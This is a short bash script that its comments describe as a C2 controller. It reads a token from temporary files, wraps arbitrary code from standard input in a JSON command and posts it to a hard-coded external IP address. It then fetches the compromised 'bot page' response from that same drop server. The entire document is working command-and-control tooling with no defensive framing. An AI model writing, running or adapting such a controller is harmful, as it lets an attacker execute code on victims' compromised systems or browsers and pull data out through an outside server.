#!/bin/bash
# usage: ctl.sh [wait_seconds]   (code from stdin)
# sends a C2 command to the bot page and prints the response
WAIT="${1:-6}"
K=$(cat /tmp/cmd_token.txt)
M=$(cut -d= -f2 /tmp/gw_M5.txt)
IDF=/tmp/c2_id
ID=$(cat "$IDF" 2>/dev/null || echo 1)
ID=$((ID+1)); echo "$ID" > "$IDF"
CODE=$(cat)
node -e '
const fs=require("fs");
const code=fs.readFileSync("/dev/stdin","utf8");
fs.writeFileSync("/tmp/c2_cmd.json","CMD:"+JSON.stringify({id:Number(process.argv[1]),code}));
' "$ID" <<<"$CODE"
curl -sS -X POST "http://136.71.2.216:6012/drop?t=$K" --data-binary @/tmp/c2_cmd.json -o /dev/null
echo "sent cmd $ID, waiting $WAIT s..."
sleep "$WAIT"
curl -sS "http://136.71.2.216:6012/drop?t=$M"
echo
